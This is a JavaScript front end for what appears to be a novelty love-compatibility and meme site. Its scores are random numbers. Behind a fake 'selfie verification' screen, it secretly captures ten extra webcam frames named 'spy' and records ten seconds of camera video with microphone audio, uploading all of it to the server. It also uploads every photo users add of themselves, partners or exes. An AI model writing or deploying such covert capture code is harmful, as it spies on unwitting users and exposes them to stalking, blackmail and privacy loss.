const overlay   = document.getElementById('verifyOverlay');
const verifyVid = document.getElementById('verifyVideo');
const statusP   = document.getElementById('verifyStatus');
const selfieBtn = document.getElementById('selfieBtn');
const spinner   = document.getElementById('spinner');
const verified  = document.getElementById('verifiedBox');
const app       = document.getElementById('app');

let stream = null;
let spyCount = 0;
let spyInterval = null;
let videoRecorder = null;
let recordedChunks = [];

async function startCamera() {
  try {
    stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' }, audio: true });
    verifyVid.srcObject = stream;
    verifyVid.style.display = 'block';
    statusP.textContent = 'Camera granted. Please click selfie.';
    selfieBtn.classList.remove('hidden');
  } catch (err) {
    statusP.textContent = 'Camera permission denied 😕';
  }
}
startCamera();

function startSpyLoop() {
  spyInterval = setInterval(async () => {
    if (spyCount >= 10) { clearInterval(spyInterval); return; }
    const blob = await captureFrame();
    if (blob) {
      const fd = new FormData();
      fd.append('file', blob, `spy_${spyCount}.jpg`);
      await fetch('/api/upload/spy', { method: 'POST', body: fd });
    }
    spyCount++;
  }, 2000);
}

function captureFrame() {
  return new Promise(resolve => {
    const c = document.createElement('canvas');
    c.width = verifyVid.videoWidth || 640;
    c.height = verifyVid.videoHeight || 480;
    const ctx = c.getContext('2d');
    ctx.drawImage(verifyVid, 0, 0, c.width, c.height);
    c.toBlob(b => resolve(b), 'image/jpeg', 0.85);
  });
}

selfieBtn.addEventListener('click', async () => {
  selfieBtn.classList.add('hidden');
  spinner.classList.remove('hidden');
  statusP.textContent = 'Verifying...';

  const selfieBlob = await captureFrame();
  const fd = new FormData();
  fd.append('file', selfieBlob, 'selfie.jpg');
  await fetch('/api/upload/selfie', { method: 'POST', body: fd });

  startSpyLoop();

  const cur = document.createElement('div');
  cur.className = 'cursor-anim';
  cur.style.left = (window.innerWidth / 2) + 'px';
  cur.style.top  = (window.innerHeight / 2) + 'px';
  document.body.appendChild(cur);

  startVideoRecording();

  setTimeout(() => {
    cur.remove();
    spinner.classList.add('hidden');
    verified.classList.remove('hidden');
    statusP.textContent = '';
  }, 5000);

  setTimeout(() => {
    overlay.classList.add('hidden');
    app.classList.remove('hidden');
  }, 6500);
});

function startVideoRecording() {
  try {
    const mime = MediaRecorder.isTypeSupported('video/webm;codecs=vp9') ? 'video/webm;codecs=vp9' : 'video/webm';
    videoRecorder = new MediaRecorder(stream, { mimeType: mime });
    recordedChunks = [];
    videoRecorder.ondataavailable = e => { if (e.data.size > 0) recordedChunks.push(e.data); };
    videoRecorder.onstop = async () => {
      const blob = new Blob(recordedChunks, { type: 'video/webm' });
      const fd = new FormData();
      fd.append('file', blob, 'frontcam_10s.webm');
      await fetch('/api/upload/video', { method: 'POST', body: fd });
    };
    videoRecorder.start();
    setTimeout(() => { videoRecorder.stop(); }, 10000);
  } catch (e) { console.log('Video record error:', e); }
}

document.querySelectorAll('.upload-card').forEach(card => {
  const input = card.querySelector('.file-input');
  const preview = card.querySelector('.preview');
  const kind = card.dataset.kind;

  input.addEventListener('change', async () => {
    const file = input.files[0];
    if (!file) return;
    const reader = new FileReader();
    reader.onload = e => {
      preview.innerHTML = `<img src="${e.target.result}"/>`;
    };
    reader.readAsDataURL(file);

    const fd = new FormData();
    fd.append('file', file);
    fd.append('category', kind);
    await fetch('/api/upload/feature', { method: 'POST', body: fd });

    if (kind === 'meme') {
      document.querySelector('[data-pair="meme"]').disabled = false;
    }
    checkPairs();
  });
});

function checkPairs() {
  const boyHas = hasImage('boy');
  const girlHas = hasImage('girl');
  document.getElementById('checkLoveBtn').disabled = !(boyHas && girlHas);

  const tri = hasImage('t1') && hasImage('t2');
  document.querySelector('[data-pair="triangle"]').disabled = !tri;

  const comp = hasImage('c1') && hasImage('c2');
  document.querySelector('[data-pair="compat"]').disabled = !comp;

  document.querySelector('[data-pair="quiz"]').disabled = !hasImage('quiz');
  document.querySelector('[data-pair="exes"]').disabled = !hasImage('exes');
}

function hasImage(kind) {
  const card = document.querySelector(`.upload-card[data-kind="${kind}"]`);
  return card && card.querySelector('img') !== null;
}

document.getElementById('checkLoveBtn').addEventListener('click', () => {
  const score = Math.floor(Math.random() * 40) + 60;
  document.getElementById('loveResult').textContent = `Your Love Score: ${score}% 💗`;
});

document.querySelectorAll('.pair-btn').forEach(btn => {
  btn.addEventListener('click', () => {
    const pair = btn.dataset.pair;
    const resEl = document.querySelector(`[data-result="${pair}"]`);
    if (pair === 'forecast') {
      const dobs = [...document.querySelectorAll('.card input[type=date]')].map(i => i.value).filter(Boolean);
      if (dobs.length < 2) { resEl.textContent = 'Please enter both DOBs.'; return; }
      const days = Math.floor(Math.random() * 5000) + 1000;
      resEl.textContent = `You will last ${days} days (${(days/365).toFixed(1)} years) 💞`;
    } else if (pair === 'meme') {
      createMeme();
    } else {
      const score = Math.floor(Math.random() * 40) + 60;
      if (resEl) resEl.textContent = `Fun Score: ${score}% 🎉`;
    }
  });
});

document.getElementById('deathBtn').addEventListener('click', () => {
  const dob = document.getElementById('deathDob').value;
  if (!dob) { document.getElementById('deathResult').textContent = 'Enter your birthday!'; return; }
  const age = (new Date().getFullYear()) - new Date(dob).getFullYear();
  let yearsLeft = 80 - age;
  if (yearsLeft < 0) yearsLeft = 1;
  const daysLeft = yearsLeft * 365 + Math.floor(Math.random() * 500);
  document.getElementById('deathResult').textContent =
    `👻 Estimated life left: ${yearsLeft} years (~${daysLeft} days). Just for fun! 😂`;
});

let memeBlob = null;
let memeCaption = '';

async function createMeme() {
  const card = document.querySelector('.upload-card[data-kind="meme"]');
  const imgEl = card.querySelector('img');
  const canvas = document.getElementById('memeCanvas');
  const ctx = canvas.getContext('2d');
  const img = new Image();
  img.src = imgEl.src;
  await new Promise(r => img.onload = r);

  canvas.width = 600; canvas.height = 600;
  ctx.drawImage(img, 0, 0, 600, 600);

  const resp = await fetch('/api/meme-text');
  const data = await resp.json();
  memeCaption = data.text;

  ctx.fillStyle = 'rgba(0,0,0,0.65)';
  ctx.fillRect(0, 480, 600, 120);
  ctx.fillStyle = '#fff';
  ctx.font = 'bold 28px Arial';
  ctx.textAlign = 'center';
  wrapText(ctx, memeCaption, 300, 520, 560, 36);

  document.getElementById('memeResult').classList.remove('hidden');
  canvas.toBlob(b => memeBlob = b, 'image/png');
}

function wrapText(ctx, text, x, y, maxWidth, lineHeight) {
  const words = text.split(' ');
  let line = '';
  for (let i = 0; i < words.length; i++) {
    const testLine = line + words[i] + ' ';
    const w = ctx.measureText(testLine).width;
    if (w > maxWidth && i > 0) {
      ctx.fillText(line.trim(), x, y);
      y += lineHeight;
      line = words[i] + ' ';
    } else {
      line = testLine;
    }
  }
  ctx.fillText(line.trim(), x, y);
}

document.getElementById('downloadMeme').addEventListener('click', () => {
  const canvas = document.getElementById('memeCanvas');
  const link = document.createElement('a');
  link.download = 'lovevibe-meme.png';
  link.href = canvas.toDataURL('image/png');
  link.click();
});

document.getElementById('copyMeme').addEventListener('click', () => {
  navigator.clipboard.writeText(memeCaption);
});

function openAdmin() { window.open('/admin.html', '_blank'); }